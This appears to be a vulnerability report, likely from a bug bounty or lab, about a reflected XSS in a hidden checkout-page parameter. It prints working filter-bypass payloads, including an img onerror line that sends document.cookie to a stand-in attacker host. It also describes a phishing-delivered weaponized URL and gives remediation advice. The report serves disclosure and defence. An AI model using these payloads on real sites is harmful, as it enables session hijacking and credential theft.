## Title
Unauthenticated Reflected XSS in number Parameter Bypasses Function and Event Handler Filter via Unicode Escaping Allows Arbitrary JavaScript Execution

## OWASP - Vulnerability
OWASP Top 10 2025 - A05 Injection

## Description
An unauthenticated Reflected Cross-Site Scripting (`XSS`) vulnerability exists in the checkout page at `https://checkout.pwnedbox.site/`. The visible input fields are encoded, but the hidden `number` parameter reflects user input into the HTTP response without context-aware output encoding. The filter blocks the literal `alert()` function and the lowercase `onerror` handler, but it is bypassable using Unicode escaping `(\u0061lert(1))` combined with a mixed-case `image` tag `(<ImG SrC=x onerror=...>)`, executing arbitrary JavaScript in a victim's browser.

## Vulnerable Endpoint
`https://checkout.pwnedbox.site/`

## Payload Used
```
  cybrnoob'"<><ImG SrC=x onerror=\u0061lert(1)>
  cybrnoob'"<><ImG SrC=x onerror=\u0066etch('https://attacker.tld/steal?c='+document.cookie)>
```

## POC / Steps to Reproduce
1. Interacting with the text boxes at `https://checkout.pwnedbox.site/` leads us to disovering both input is encoded as can be seen from the source code.
    <img width="960" height="540" alt="SCR-20261129-kxgy" src="https://github.com/user-attachments/assets/f7d35d2a-5361-4039-90ab-83688bc40457" />
    <img width="960" height="540" alt="SCR-20261129-kxhn" src="https://github.com/user-attachments/assets/0f74016d-b5e1-419a-a36a-2c0682caa42c" />
    
2. Searching for other hidden parameters, we find the `cat`, `id`, `number`, `page` and `page.id` parameters.
    <img width="1063" height="123" alt="Screenshot 2026-11-29 at 12 08 24 PM" src="https://github.com/user-attachments/assets/608c4d52-0691-48a2-a0c3-f186400ed326" />

3. We can see that all the above paraemeters show reflected values in the source code.
    <img width="588" height="397" alt="Screenshot 2026-11-29 at 12 13 07 PM" src="https://github.com/user-attachments/assets/df8dc4ec-170d-4d84-9b8a-e292d88895b0" />

4. Insert the payload into the `number` parameter to see if it is reflected.
  - Here it can be seen that the functions `alert()` and the event handler `onerror` are filtered.
    <img width="960" height="540" alt="SCR-20261129-leqc" src="https://github.com/user-attachments/assets/96198f4a-ed8a-46a5-96ce-444035b2a3c6" />
    <img width="960" height="540" alt="SCR-20261129-lexo" src="https://github.com/user-attachments/assets/40fbfa07-1de8-429c-b47e-e4b332023d19" />

5. Trying other payloads like `cybrnoob'"<><ImG SrC=x onerror=\u0061lert(1)>` shows payload execution and is reflected in the source code.
  - Here we URL Encoded the character `a` in `alert()` to bypass the filter mechanism.
    <img width="960" height="540" alt="SCR-20261129-lhcq" src="https://github.com/user-attachments/assets/dcfa5bc5-3e21-4e12-92fe-e80e306cd52c" />
    <img width="960" height="540" alt="SCR-20261129-lheu" src="https://github.com/user-attachments/assets/44dfbc28-ec57-4474-a258-3f58ae977e01" />

6. Craft a weaponized URL (e.g., `https://checkout.pwnedbox.site/?number=<ImG SrC=x onerror=\u0066etch('https://attacker.tld/steal?c='+document.cookie)>`) and deliver it to a victim via phishing, malicious link, or social engineering; upon opening the link, the payload executes in the victim's browser origin without any user interaction beyond clicking the link.

## Impact / Risk
1. An attacker can steal session cookies and impersonate the victim.
2. Malicious script can display fake login forms and steal credentials.
3. The script can redirect users, alter page content, or perform actions on their behalf.

## Recommendation
1. Never trust any user input. Treat the hidden parameters as untrusted even though it is hidden from the UI.
2. Sanitize the input and remove HTML tags server-side instead of relying on a case-sensitive blocklist.
3. Apply context-aware HTML encoding on output so reflected input is rendered as text and never as executable markup.
4. Values placed inside a <title> element must be HTML-entity encoded so that `</title>` cannot break out of the context.
5. Use a vetted encoding library, add a restrictive Content Security Policy, and set HttpOnly and SameSite on session cookies as defense in depth.
